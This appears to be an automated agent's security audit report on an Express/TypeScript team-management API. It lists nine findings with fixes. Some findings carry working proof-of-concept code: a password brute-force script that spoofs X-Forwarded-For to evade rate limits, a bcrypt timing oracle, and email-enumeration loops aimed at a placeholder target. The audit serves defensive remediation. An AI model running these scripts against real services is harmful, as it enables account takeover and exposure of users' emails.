HYDRA_AGENT: destroyer
SESSION: b8a8b3b5
STAGE: destroyer_done
CYCLE: 1
TARGET: source-code-audit (sessions/b8a8b3b5/app/)
FINDINGS_COUNT: 9
CRITICAL: 0 HIGH: 1 MEDIUM: 3 LOW: 3 INFORMATIONAL: 2
---

# Destroyer Security Audit Report — Cycle 1

**Session:** b8a8b3b5 | **Cycle:** 1 | **Date:** 2026-03-21
**Methodology:** Static source code analysis of `sessions/b8a8b3b5/app/`. No live target was available; all findings are verified against actual source code.

**Architecture analyzed:** Express 4.21.2 + TypeScript + Prisma 6.3.1 + PostgreSQL 16 + jose 5.9.6 (HS256 JWT) + bcryptjs 2.4.3 + Zod 3.24.1 + express-rate-limit 7.5.0

---

## Findings

---

### VULN-001: Rate Limit Bypass via X-Forwarded-For Header Spoofing
**Severity:** HIGH
**CVSS Score:** 7.5 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**Category:** A07:2021 — Identification and Authentication Failures (CWE-307)

**Description:**
The application sets `app.set("trust proxy", 1)` in `src/app.ts` (line 14). This tells Express to trust the first entry in the `X-Forwarded-For` header as the client IP. The `express-rate-limit` middleware uses `req.ip` (which derives from this trusted proxy setting) to key rate limits per client. However, the `docker-compose.yml` exposes port 8080 directly to the network with no reverse proxy configured in front of the application. Any client can set `X-Forwarded-For` to an arbitrary value, and `express-rate-limit` will treat each unique spoofed IP as a separate client — completely bypassing all three rate limiters (registration: 5/hr, login: 10/15min, general: 100/15min).

**Steps to Reproduce:**
1. Send 10 login attempts (exhausting the login rate limit for your real IP)
2. Receive `429 Too many login attempts` on the 11th attempt
3. Add `X-Forwarded-For: 1.2.3.4` header — request proceeds with a fresh rate limit window
4. Repeat with different IPs indefinitely

**Proof of Concept:**
```bash
# First, exhaust the rate limit
for i in $(seq 1 11); do
  curl -s -o /dev/null -w "Attempt $i: HTTP %{http_code}\n" \
    -X POST http://TARGET:8080/auth/login \
    -H "Content-Type: application/json" \
    -d '{"email":"victim@example.com","password":"wrong'$i'"}'
done
# Attempt 11 returns 429

# Now bypass with spoofed X-Forwarded-For
curl -s -w "HTTP %{http_code}\n" \
  -X POST http://TARGET:8080/auth/login \
  -H "Content-Type: application/json" \
  -H "X-Forwarded-For: 10.0.0.1" \
  -d '{"email":"victim@example.com","password":"attempt12"}'
# Returns 401 (not 429) — rate limit bypassed
```

```python
#!/usr/bin/env python3
"""Unlimited brute force via X-Forwarded-For rotation."""
import requests, random

TARGET = "http://TARGET:8080"
EMAIL = "victim@example.com"

with open("passwords.txt") as f:
    passwords = [line.strip() for line in f]

for i, pw in enumerate(passwords, 1):
    spoofed = f"{random.randint(1,254)}.{random.randint(0,254)}.{random.randint(0,254)}.{random.randint(1,254)}"
    resp = requests.post(f"{TARGET}/auth/login",
        json={"email": EMAIL, "password": pw},
        headers={"X-Forwarded-For": spoofed})
    if resp.status_code == 200:
        print(f"[SUCCESS] Password found: {pw} (attempt {i})")
        print(f"Token: {resp.json()['token']}")
        break
    if i % 100 == 0:
        print(f"[...] {i} attempts, zero rate limiting")
```

**Evidence:**
- `src/app.ts` line 14: `app.set("trust proxy", 1)` — trusts X-Forwarded-For
- `src/middleware/rateLimiter.ts`: all three limiters use default `req.ip` keying
- `docker-compose.yml` lines 21-23: app exposed directly on `ports: ["8080:8080"]` with no reverse proxy service defined

**Impact:** All three rate limiters (registration, login, general) are completely ineffective. An attacker can perform unlimited brute-force attacks against any account, unlimited registration spam, and unlimited API abuse by rotating the `X-Forwarded-For` header value on each request.

**Suggested Fix:**
1. Remove `trust proxy` or set it to `false` when no reverse proxy is deployed
2. If a reverse proxy IS used, configure the proxy to overwrite `X-Forwarded-For` with the actual client IP, and set `trust proxy` to the proxy's subnet
3. Consider using a custom `keyGenerator` in express-rate-limit that falls back to the TCP socket address (`req.socket.remoteAddress`) instead of trusting headers

---

### VULN-002: Timing-Based Email Enumeration on Login
**Severity:** MEDIUM
**CVSS Score:** 5.3 (AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N)
**Category:** A07:2021 — Identification and Authentication Failures (CWE-208)

**Description:**
The login handler in `src/routes/auth.ts` (lines 67-103) has a timing side-channel. When a user does not exist, the handler returns immediately after the database lookup (~1-5ms). When a user exists but the password is wrong, the handler performs a bcrypt comparison (12 rounds, ~200-500ms) before returning the same 401 response. Despite the identical error message ("Invalid email or password"), the response time difference is large enough to distinguish the two cases with statistical confidence, even over the network.

**Steps to Reproduce:**
1. Register a test user with a known email
2. Send 50 login attempts to the known email with a wrong password — measure average response time
3. Send 50 login attempts to a non-existent email with the same wrong password — measure average response time
4. The known email will have ~200-500ms higher average response time

**Proof of Concept:**
```python
#!/usr/bin/env python3
"""Timing-based email enumeration via login endpoint."""
import requests, time, statistics

TARGET = "http://TARGET:8080"

def measure_login(email, n=30):
    times = []
    for _ in range(n):
        start = time.perf_counter()
        requests.post(f"{TARGET}/auth/login",
            json={"email": email, "password": "wrongpassword1"})
        elapsed = (time.perf_counter() - start) * 1000
        times.append(elapsed)
    return statistics.mean(times), statistics.stdev(times)

# Probe target email
known_mean, known_std = measure_login("admin@example.com")
unknown_mean, unknown_std = measure_login("nonexistent-xyz@example.com")

print(f"Known email:   {known_mean:.1f}ms ± {known_std:.1f}ms")
print(f"Unknown email: {unknown_mean:.1f}ms ± {unknown_std:.1f}ms")
print(f"Delta: {known_mean - unknown_mean:.1f}ms")

if known_mean - unknown_mean > 100:
    print("[VULNERABLE] Email exists — bcrypt timing oracle detected")
else:
    print("[OK] No significant timing difference")
```

**Evidence:**
- `src/routes/auth.ts` lines 76-79: early return when user not found (no bcrypt)
- `src/routes/auth.ts` lines 83-84: bcrypt comparison only when user exists
- `src/lib/auth.ts` line 8: `SALT_ROUNDS = 12` — each bcrypt compare takes ~200-500ms

**Impact:** An attacker can determine whether any email address is registered by measuring response times. Combined with VULN-001 (rate limit bypass), this enables efficient enumeration of all registered email addresses.

**Suggested Fix:**
When the user is not found, perform a dummy bcrypt comparison against a pre-computed hash to equalize response times:
```typescript
const DUMMY_HASH = await hashPassword("dummy-equalization-value");
// In login handler, when user not found:
if (!user) {
    await verifyPassword(password, DUMMY_HASH); // equalize timing
    res.status(401).json({ message: "Invalid email or password" });
    return;
}
```

---

### VULN-003: Email Enumeration via Registration Endpoint
**Severity:** MEDIUM
**CVSS Score:** 5.3 (AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N)
**Category:** A07:2021 — Identification and Authentication Failures (CWE-204)

**Description:**
The registration handler in `src/routes/auth.ts` (lines 29-34) returns a distinct HTTP 409 response with message "Email already registered" when an email is already in use, versus HTTP 201 for a successful registration. This allows an attacker to determine whether any email address has a registered account.

While the login endpoint correctly uses a generic "Invalid email or password" message, the registration endpoint undermines this protection by providing a definitive oracle for email existence.

**Steps to Reproduce:**
1. Attempt to register with a known existing email
2. Observe HTTP 409 "Email already registered"
3. Attempt to register with a non-existent email
4. Observe HTTP 201 (account created)

**Proof of Concept:**
```bash
# Probe whether an email is registered
curl -s -w "\nHTTP %{http_code}" -X POST http://TARGET:8080/auth/register \
  -H "Content-Type: application/json" \
  -d '{"email":"target@example.com","password":"Probe12345","name":"probe"}'

# If registered:   409 {"message":"Email already registered"}
# If not:          201 {"user":{"id":"...","email":"target@example.com","name":"probe"},"token":"..."}
```

```python
#!/usr/bin/env python3
"""Enumerate registered emails via registration endpoint."""
import requests

TARGET = "http://TARGET:8080"
emails = ["admin@example.com", "user@example.com", "test@example.com",
          "ceo@company.com", "hr@company.com", "finance@company.com"]

for email in emails:
    resp = requests.post(f"{TARGET}/auth/register",
        json={"email": email, "password": "Probe12345!", "name": "probe"},
        headers={"X-Forwarded-For": f"10.{hash(email)%255}.0.1"})  # bypass rate limit
    exists = resp.status_code == 409
    print(f"{'[EXISTS]' if exists else '[NEW]  '} {email}")
    # Clean up: if we accidentally created an account, note it
```

**Evidence:**
- `src/routes/auth.ts` lines 30-34: explicit 409 when email exists
- `src/routes/auth.ts` lines 52-56: P2002 race condition also returns 409

**Impact:** Attacker can enumerate all registered email addresses. Combined with VULN-001 (rate limit bypass), this can be done at scale without throttling. The confirmed emails can then be targeted for credential stuffing or phishing attacks.

**Suggested Fix:**
Return a uniform 200/201 response regardless of whether the email already exists, and send a verification email to the address. Alternatively, if email verification is not implemented, accept this as a known trade-off but ensure rate limiting is effective (fix VULN-001).

---

### VULN-004: User Existence Disclosure via Add Member Endpoint
**Severity:** MEDIUM
**CVSS Score:** 4.3 (AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N)
**Category:** A07:2021 — Identification and Authentication Failures (CWE-204)

**Description:**
The add-member handler in `src/routes/members.ts` (lines 32-37) returns distinct responses depending on whether a target email is registered: HTTP 404 "User not found" when the email is not registered, versus HTTP 201 (member added) or HTTP 409 (already a member). Any authenticated user who owns a team can use this to probe whether arbitrary emails are registered in the system.

**Steps to Reproduce:**
1. Register and log in as any user
2. Create a team
3. POST `/teams/:teamId/members` with `{"email": "probe@example.com", "role": "member"}`
4. HTTP 404 "User not found" = email not registered; HTTP 201 = email is registered

**Proof of Concept:**
```bash
# Create account and team first
TOKEN=$(curl -s -X POST http://TARGET:8080/auth/register \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker@test.com","password":"Attack123!","name":"attacker"}' | jq -r .token)

TEAM_ID=$(curl -s -X POST http://TARGET:8080/teams \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"name":"probe-team"}' | jq -r .id)

# Enumerate emails
for email in victim1@corp.com victim2@corp.com admin@corp.com; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    "http://TARGET:8080/teams/$TEAM_ID/members" \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer $TOKEN" \
    -d "{\"email\":\"$email\",\"role\":\"member\"}")
  if [ "$STATUS" = "404" ]; then
    echo "[NOT REGISTERED] $email"
  elif [ "$STATUS" = "201" ]; then
    echo "[REGISTERED] $email (also added to team — clean up needed)"
  fi
done
```

**Evidence:**
- `src/routes/members.ts` lines 33-37: explicit 404 for non-existent user email

**Impact:** Any authenticated team owner can enumerate registered email addresses. The side effect of successful probes (user gets added to the team) is visible to the target user and makes the attack somewhat noisy, but a dedicated attacker could delete members after probing.

**Suggested Fix:**
Return a uniform 404 "User not found" response regardless of whether the email exists or not. Alternatively, return a generic "Member could not be added" message. The current 409 "already a member" response is also informative but is less sensitive since it only confirms what the team owner already knows.

---

### VULN-005: Missing Critical Security Headers
**Severity:** LOW
**CVSS Score:** 3.7 (AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N)
**Category:** A05:2021 — Security Misconfiguration (CWE-693)

**Description:**
The application sets some security headers in `src/app.ts` (lines 23-29): `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`, `X-XSS-Protection: 0`, and removes `X-Powered-By`. However, several recommended security headers are missing:

- **`Strict-Transport-Security`** (HSTS) — Without this, connections can be downgraded from HTTPS to HTTP via SSL-stripping attacks
- **`Content-Security-Policy`** — No CSP header is set at all, providing no protection against XSS (though this is an API-only app, CSP can still protect against content-type confusion)
- **`Referrer-Policy`** — No referrer policy, so full referrer URLs may leak sensitive path information
- **`Cache-Control`** — API responses containing sensitive data (tokens, user info) have no cache-control headers, and may be cached by proxies or browsers
- **`Permissions-Policy`** — Not set (minor for API-only)

**Steps to Reproduce:**
```bash
curl -s -I http://TARGET:8080/health | grep -iE '(strict-transport|content-security|referrer-policy|cache-control|permissions-policy)'
# Empty — none of these headers are present
```

**Evidence:**
- `src/app.ts` lines 23-29: only 3 security headers set, missing HSTS/CSP/Referrer-Policy/Cache-Control

**Impact:** Defense-in-depth headers are missing. SSL-stripping is possible without HSTS. API responses may be cached by intermediary proxies, potentially exposing authentication tokens. No CSP means any content-type sniffing attack has no additional defense layer.

**Suggested Fix:**
Add these headers in the security middleware:
```typescript
res.setHeader("Strict-Transport-Security", "max-age=31536000; includeSubDomains");
res.setHeader("Content-Security-Policy", "default-src 'none'; frame-ancestors 'none'");
res.setHeader("Referrer-Policy", "no-referrer");
res.setHeader("Cache-Control", "no-store");
```

---

### VULN-006: In-Memory Rate Limiting Not Suitable for Production
**Severity:** LOW
**CVSS Score:** 3.7 (AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:L/A:N)
**Category:** A07:2021 — Identification and Authentication Failures (CWE-307)

**Description:**
The `express-rate-limit` middleware in `src/middleware/rateLimiter.ts` uses the default in-memory store. This has two weaknesses:

1. **Restart resets all counters:** The Docker configuration uses `restart: unless-stopped`. Any process crash resets all rate limit state, immediately re-enabling an attacker who was previously throttled.
2. **No cross-instance sharing:** If the application is ever scaled horizontally (multiple containers), each instance maintains independent rate limit counters, effectively multiplying the allowed requests by the number of instances.

**Steps to Reproduce:**
1. Exhaust the login rate limit (10 requests in 15 minutes)
2. Crash the application (e.g., via a large request causing memory pressure)
3. The container restarts automatically — all rate limits are reset
4. Resume brute-force attack with fresh counters

**Evidence:**
- `src/middleware/rateLimiter.ts`: no `store` option specified (defaults to `MemoryStore`)
- `docker-compose.yml` line 22: `restart: unless-stopped`

**Impact:** Rate limiting can be circumvented by triggering application restarts. In a multi-instance deployment, rate limits are per-instance and trivially circumvented.

**Suggested Fix:**
For production, use `rate-limit-redis` or `rate-limit-postgresql` as the store backend. For the current single-instance deployment, document this as an accepted trade-off.

---

### VULN-007: Missing JWT Issuer and Audience Claims
**Severity:** LOW
**CVSS Score:** 3.1 (AV:N/AC:H/PR:L/UI:N/S:U/C:L/I:N/A:N)
**Category:** A02:2021 — Cryptographic Failures (CWE-345)

**Description:**
The JWT generation in `src/lib/auth.ts` (lines 48-57) does not set `iss` (issuer) or `aud` (audience) claims, and the verification in `jwtVerify()` does not validate them:

```typescript
const token = await new SignJWT({ email })
    .setProtectedHeader({ alg: "HS256" })
    .setSubject(userId)
    .setJti(jti)
    .setIssuedAt()
    .setExpirationTime(`${JWT_EXPIRY_SECONDS}s`)
    .sign(jwtSecretKey);
```

Without issuer/audience binding, if any other service shares the same JWT_SECRET (even accidentally, e.g., via a shared secrets manager or copy-pasted configuration), tokens from one service would be accepted by the other.

**Steps to Reproduce:**
1. Deploy a second service using the same JWT_SECRET
2. Obtain a valid JWT from the second service
3. Present it to this application's authenticated endpoints — it will be accepted

**Evidence:**
- `src/lib/auth.ts` lines 49-56: no `.setIssuer()` or `.setAudience()` calls
- `src/lib/auth.ts` lines 61-63: `jwtVerify` called without `issuer` or `audience` options

**Impact:** Cross-service token confusion in environments where the JWT_SECRET is shared. Low likelihood in single-service deployments but represents a defense-in-depth gap.

**Suggested Fix:**
Add issuer and audience to token generation and verification:
```typescript
// Generation
.setIssuer("hydra-teams-api")
.setAudience("hydra-teams-api")

// Verification
await jwtVerify(token, jwtSecretKey, {
    algorithms: ["HS256"],
    issuer: "hydra-teams-api",
    audience: "hydra-teams-api",
});
```

---

### VULN-008: Dockerfile Uses npm install Without Lockfile
**Severity:** INFORMATIONAL
**CVSS Score:** N/A
**Category:** A08:2021 — Software and Data Integrity Failures (CWE-353)

**Description:**
The `Dockerfile` (lines 7-8) uses `npm install --ignore-scripts` instead of `npm ci`, and no `package-lock.json` file exists in the project:

```dockerfile
COPY package.json ./
RUN npm install --ignore-scripts
```

Without a lockfile, `npm install` resolves dependency versions fresh on each build based on the semver ranges in `package.json`. This means:
1. Builds are non-reproducible — different builds may get different dependency versions
2. No integrity verification — npm cannot verify package checksums without a lockfile
3. Dependency substitution risk — a compromised or malicious version of a dependency within the semver range would be silently installed

**Evidence:**
- `Dockerfile` line 8: `RUN npm install --ignore-scripts` (not `npm ci`)
- No `package-lock.json` found in the file listing

**Impact:** Supply chain attack vector. A compromised package version within the specified semver ranges would be automatically installed on the next build. Non-reproducible builds make it difficult to audit exactly what code is running.

**Suggested Fix:**
1. Generate a `package-lock.json` by running `npm install` locally and committing the lockfile
2. Change the Dockerfile to use `npm ci --ignore-scripts` which requires and enforces the lockfile
3. This applies to both the builder stage (line 8) and production stage (line 30)

---

### VULN-009: .env.example Contains Weak Default Credentials
**Severity:** INFORMATIONAL
**CVSS Score:** N/A
**Category:** A07:2021 — Identification and Authentication Failures (CWE-1393)

**Description:**
The `.env.example` file ships with weak default values:

```
DATABASE_URL=postgresql://hydra:changeme@localhost:5433/hydra_teams?schema=public
POSTGRES_PASSWORD=changeme
JWT_SECRET=your-secret-key-at-least-32-characters-long
```

The `JWT_SECRET` example value (`your-secret-key-at-least-32-characters-long`) is 43 characters, passing the `secret.length < 32` validation in `initAuth()`. If a developer copies `.env.example` to `.env` without changing the values, the application will start with a known, predictable secret.

The `docker-compose.yml` uses `${JWT_SECRET:?JWT_SECRET is required}` (fail-if-unset syntax), which correctly prevents starting without the variable set. However, if the variable IS set to the example value, it will be accepted.

**Evidence:**
- `.env.example` line 8: `JWT_SECRET=your-secret-key-at-least-32-characters-long` (43 chars, passes length check)
- `src/lib/auth.ts` lines 25-28: only validates length ≥ 32, no known-defaults check
- `docker-compose.yml` line 31: uses `${JWT_SECRET:?...}` (correct fail-if-unset, but doesn't prevent weak values)

**Impact:** Developers who copy `.env.example` to `.env` without modifying secrets will run the application with a predictable JWT secret, enabling JWT forgery. The docker-compose correctly requires the variable to be set, mitigating the worst case of having NO secret, but does not prevent weak secrets.

**Suggested Fix:**
1. Add a known-defaults check in `initAuth()` that rejects common placeholder values:
```typescript
const KNOWN_WEAK = ["your-secret-key", "changeme", "secret", "jwt_secret"];
if (KNOWN_WEAK.some(weak => secret.toLowerCase().includes(weak))) {
    throw new Error("JWT_SECRET appears to be a placeholder — set a random value");
}
```
2. Use a non-functional placeholder in `.env.example`: `JWT_SECRET=CHANGE_ME_run_openssl_rand_base64_32`

---

## Vectors Tested — No Vulnerability Found

| Vector | Result | Notes |
|--------|--------|-------|
| **SQL Injection** | **Not Vulnerable** | All queries use Prisma ORM with parameterized queries. Only `$queryRaw` is the health check `SELECT 1` with no user input. |
| **NoSQL Injection** | **N/A** | PostgreSQL is used, not a NoSQL database. |
| **Command Injection** | **Not Vulnerable** | No `exec`, `spawn`, `eval`, or shell commands anywhere in the codebase. |
| **XSS** | **N/A** | API-only, no HTML rendering. All responses are JSON. |
| **CSRF** | **Not Vulnerable** | Bearer token authentication is not automatically attached by browsers. No cookie-based auth. |
| **JWT `alg: none`** | **Not Vulnerable** | `jose.jwtVerify()` enforces `algorithms: ["HS256"]`. Cannot downgrade to `none`. |
| **JWT Weak Secret** | **Partially Mitigated** | `initAuth()` enforces 32-char minimum. No known-defaults check, but docker-compose requires variable to be set. See VULN-009 for remaining gap. |
| **IDOR (Teams)** | **Not Vulnerable** | `findOwnedTeam()` always filters by both `id` AND `ownerId`. Non-owners get uniform 404. |
| **IDOR (Members)** | **Not Vulnerable** | All member operations first verify team ownership via `findOwnedTeam()`, then confirm member belongs to that team. |
| **Mass Assignment** | **Not Vulnerable** | Zod schemas strip unknown fields. `ownerId` is always set from `req.user.id`, never from request body. Team PATCH only allows `name` and `description`. |
| **Vertical Privilege Escalation** | **Not Vulnerable** | Authorization is based on `team.ownerId` (database column), not on the member role. The member `owner` role grants no additional permissions. |
| **Owner Self-Protection** | **Working** | Owner cannot demote self (`src/routes/members.ts` line 147) or remove self (line 205). |
| **Token Revocation** | **Working** | Logout adds JTI to denylist. `verifyToken()` checks denylist on every request. |
| **Path Traversal** | **Not Vulnerable** | No file handling, no user-controlled file paths. |
| **Sensitive Endpoints** | **Not Vulnerable** | Only `/health` is unauthenticated; returns minimal `{"status":"healthy","timestamp":"..."}`. No `/metrics`, `/debug`, `/admin`, `/.env` routes. |
| **Password Storage** | **Secure** | bcryptjs with 12 rounds, correct hash/compare usage. |
| **Error Info Leakage** | **Not Vulnerable** | Global error handler returns generic "Internal server error" in production. Stack traces only logged in development. |
| **Session Fixation** | **Not Vulnerable** | New JWT with fresh JTI (`crypto.randomUUID()`) created on each login/register. |
| **SSTI** | **Not Vulnerable** | No template engine used. API-only with `res.json()` responses. |
| **Cascade Delete** | **Working** | `onDelete: Cascade` on User→Team and Team→Member foreign keys. |
| **Graceful Shutdown** | **Working** | SIGTERM/SIGINT handlers with 10s timeout, DB disconnect, timer cleanup. |
| **Body Size Limit** | **Working** | `express.json({ limit: "16kb" })` prevents large payload DoS. |

---

## Risk Summary

| Severity | Count | Key Finding |
|----------|-------|-------------|
| CRITICAL | 0 | — |
| HIGH | 1 | Rate limit bypass via X-Forwarded-For spoofing enables unlimited brute force |
| MEDIUM | 3 | Timing-based email enumeration on login; email enumeration via registration; user enumeration via add-member |
| LOW | 3 | Missing security headers; in-memory rate limiting; missing JWT iss/aud claims |
| INFO | 2 | No lockfile in Dockerfile; weak .env.example defaults |

---

## Overall Assessment

The application demonstrates solid security fundamentals: Prisma prevents SQL injection, all inputs are Zod-validated, JWT implementation uses `jose` with algorithm pinning and a token denylist, bcrypt with 12 rounds handles passwords, ownership-based authorization uses a fail-closed pattern returning uniform 404s, and the Dockerfile runs as a non-root user.

**The primary exploitable finding is VULN-001 (rate limit bypass).** Because `trust proxy` is enabled but no reverse proxy is deployed, all three rate limiters are completely ineffective. An attacker can perform unlimited brute-force attacks against any account by rotating `X-Forwarded-For` headers. This transforms the three MEDIUM enumeration findings (VULN-002, VULN-003, VULN-004) from low-impact reconnaissance into practical attack enablers.

**Priority fixes for Cycle 2:**
1. Fix `trust proxy` configuration or add a custom rate-limit key generator that ignores `X-Forwarded-For` when no trusted proxy exists (HIGH)
2. Add dummy bcrypt comparison in the login handler when user is not found to eliminate timing oracle (MEDIUM)
3. Add `Cache-Control: no-store`, `Strict-Transport-Security`, and `Referrer-Policy` headers (LOW)
4. Add `iss`/`aud` claims to JWT generation and verification (LOW)
5. Generate and commit `package-lock.json`, switch Dockerfile to `npm ci` (INFO)

The authorization model (ownership-based via `team.ownerId`) is correctly implemented and was not breakable. The member `owner` role is semantically confusing (it grants no additional permissions beyond `member` role since all authorization checks use `team.ownerId`), but this is a design concern rather than a security vulnerability.
